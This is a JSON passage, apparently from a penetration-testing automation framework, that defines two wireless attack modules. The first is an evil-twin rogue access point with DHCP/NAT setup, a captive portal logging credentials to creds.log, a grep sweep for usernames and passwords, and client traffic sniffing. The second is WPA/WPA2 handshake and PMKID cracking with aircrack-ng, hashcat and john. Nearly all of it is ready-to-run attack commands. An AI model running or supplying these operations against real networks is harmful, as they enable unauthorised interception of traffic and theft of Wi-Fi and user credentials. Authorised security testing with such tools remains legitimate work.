              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "hostapd_gen.py",
            "--ssid",
            "{ssid}",
            "--channel",
            "6",
            "--out",
            "{artifacts}/et/hostapd.conf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hostapd Conf Review",
          "label": "Hostapd Conf Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_hostapd_conf_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/et/hostapd.conf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rogue Ap Start",
          "label": "Rogue Ap Start",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_rogue_ap_start_hostapd.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "hostapd",
          "args": [
            "{artifacts}/et/hostapd.conf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dnsmasq Conf Build",
          "label": "Dnsmasq Conf Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_dnsmasq_conf_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "dnsmasq_gen.py",
            "--dhcp-range",
            "10.0.0.10,10.0.0.100",
            "--out",
            "{artifacts}/et/dnsmasq.conf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dhcp Dns Service Start",
          "label": "Dhcp Dns Service Start",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_dhcp_dns_service_start_dnsmasq.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "dnsmasq",
          "args": [
            "-C",
            "{artifacts}/et/dnsmasq.conf",
            "-d"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ap Iface Addr Assign",
          "label": "Ap Iface Addr Assign",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_ap_iface_addr_assign_ip.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "ip",
          "args": [
            "addr",
            "add",
            "10.0.0.1/24",
            "dev",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Nat Masquerade Enable",
          "label": "Nat Masquerade Enable",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_nat_masquerade_enable_iptables.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "iptables",
          "args": [
            "-t",
            "nat",
            "-A",
            "POSTROUTING",
            "-o",
            "eth0",
            "-j",
            "MASQUERADE"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Forward Rule Enable",
          "label": "Forward Rule Enable",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_forward_rule_enable_iptables.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "iptables",
          "args": [
            "-A",
            "FORWARD",
            "-i",
            "{iface}",
            "-j",
            "ACCEPT"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Captive Portal Serve",
          "label": "Captive Portal Serve",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_captive_portal_serve_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "portal_serve.py",
            "--port",
            "80",
            "--log",
            "{artifacts}/et/creds.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Portal Page Verify",
          "label": "Portal Page Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_portal_page_verify_curl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "http://10.0.0.1/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cred Log Sweep",
          "label": "Cred Log Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_cred_log_sweep_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-rniE",
            "(user(name)?|pass(word)?)[=:]",
            "{artifacts}/et/creds.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Traffic Sniff",
          "label": "Client Traffic Sniff",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_client_traffic_sniff_tcpdump.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "{iface}",
            "-nn",
            "-w",
            "{artifacts}/et/et_traffic.pcap",
            "-c",
            "2000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dhcp Client Extract",
          "label": "Dhcp Client Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_dhcp_client_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/et/et_traffic.pcap",
            "-Y",
            "dhcp",
            "-T",
            "fields",
            "-e",
            "dhcp.option.hostname",
            "-e",
            "eth.src"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Assoc Client Watch",
          "label": "Assoc Client Watch",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_assoc_client_watch_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}mon",
            "--bssid",
            "{rogue_bssid}",
            "-w",
            "{artifacts}/et/assoc"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Traffic Cap Verify",
          "label": "Traffic Cap Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_traffic_cap_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/et/et_traffic.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Et Evidence Hash",
          "label": "Et Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_et_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/et/creds.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Assoc Client Count",
          "label": "Assoc Client Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_assoc_client_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/et/clients.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Et Report Build",
          "label": "Et Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_evil_twin_et_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            },
            {
              "key": "rogue_bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rogue_bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "et_report.py",
            "--in",
            "{artifacts}/et/",
            "--out",
            "{artifacts}/et_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.wpa-crack",
      "phase": "wireless",
      "label": "WPA CRACK",
      "summary": "Offline WPA/WPA2-PSK cracking across hash modes",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "cap",
          "type": "file",
          "required": false,
          "default": "{artifacts}/hs/target_hs-01.cap"
        },
        {
          "key": "bssid",
          "type": "target",
          "required": true
        },
        {
          "key": "ssid",
          "type": "text",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Straight Dict Crack",
          "label": "Straight Dict Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_straight_dict_crack_aircrack_ng.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aircrack-ng",
          "args": [
            "-b",
            "{bssid}",
            "{cap}",
            "-w",
            "{wl:passwords/rockyou.txt}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rule Based Crack",
          "label": "Rule Based Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_rule_based_crack_aircrack_ng.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aircrack-ng",
          "args": [
            "-b",
            "{bssid}",
            "{cap}",
            "-w",
            "{wl:passwords/rockyou.txt}",
            "-r",
            "{wl:rules/best66.rule}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ssid Wordlist Gen Crack",
          "label": "Ssid Wordlist Gen Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_ssid_wordlist_gen_crack_aircrack_ng.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aircrack-ng",
          "args": [
            "-b",
            "{bssid}",
            "{cap}",
            "-w",
            "{artifacts}/ssid_wordlist.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ssid Pattern Wordlist Build",
          "label": "Ssid Pattern Wordlist Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_ssid_pattern_wordlist_build_crunch.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "crunch",
          "args": [
            "8",
            "12",
            "abcdefghijklmnopqrstuvwxyz0123456789",
            "-o",
            "{artifacts}/ssid_wordlist.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cap To 22000 Convert",
          "label": "Cap To 22000 Convert",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_cap_to_22000_convert_hcxpcapngtool.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hcxpcapngtool",
          "args": [
            "-o",
            "{artifacts}/hs/wpa.22000",
            "{cap}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "22000 Straight Crack",
          "label": "22000 Straight Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_22000_straight_crack_hashcat.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "22000",
            "-a",
            "0",
            "{artifacts}/hs/wpa.22000",
            "{wl:passwords/rockyou.txt}",
            "--potfile-disable"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "22000 Rule Crack",
          "label": "22000 Rule Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_22000_rule_crack_hashcat.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "22000",
            "-a",
            "0",
            "{artifacts}/hs/wpa.22000",
            "{wl:passwords/rockyou.txt}",
            "-r",
            "{wl:rules/dive.rule}",
            "--potfile-disable"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "22000 Mask Crack",
          "label": "22000 Mask Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_22000_mask_crack_hashcat.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "22000",
            "-a",
            "3",
            "{artifacts}/hs/wpa.22000",
            "?l?l?l?l?l?d?d?d?d",
            "--potfile-disable"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "16800 Pmkid Crack",
          "label": "16800 Pmkid Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_16800_pmkid_crack_hashcat.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "16800",
            "-a",
            "0",
            "{artifacts}/pmkid.16800",
            "{wl:passwords/rockyou.txt}",
            "--potfile-disable"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "John 22000 Crack",
          "label": "John 22000 Crack",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_john_22000_crack_john.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "john",
          "args": [
            "--format=wpapsk",
            "--wordlist={wl:passwords/rockyou.txt}",
            "{artifacts}/hs/wpapsk.john"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Potfile Pass Extract",
          "label": "Potfile Pass Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_potfile_pass_extract_grep.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "{ssid}",
            "~/.hashcat/hashcat.potfile"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wordlist Size Check",
          "label": "Wordlist Size Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_wordlist_size_check_wc.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{wl:passwords/rockyou.txt}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cap Artifact Verify",
          "label": "Cap Artifact Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_cap_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{cap}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Crack Evidence Hash",
          "label": "Crack Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_crack_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/hs/wpa.22000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Crack Report Build",
          "label": "Crack Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_crack_report_build_python3.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "wpa_crack_report.py",
            "--in",
            "{artifacts}/hs/wpa.22000",
            "--out",
            "{artifacts}/wpa_crack.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Cracked Password Review",
          "label": "Cracked Password Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_cracked_password_review_cat.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/wpa_cracked.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Candidate List Dedup",
          "label": "Candidate List Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa_crack_candidate_list_dedup_sort.txt",
          "inputs": [
            {
              "key": "cap",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cap"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
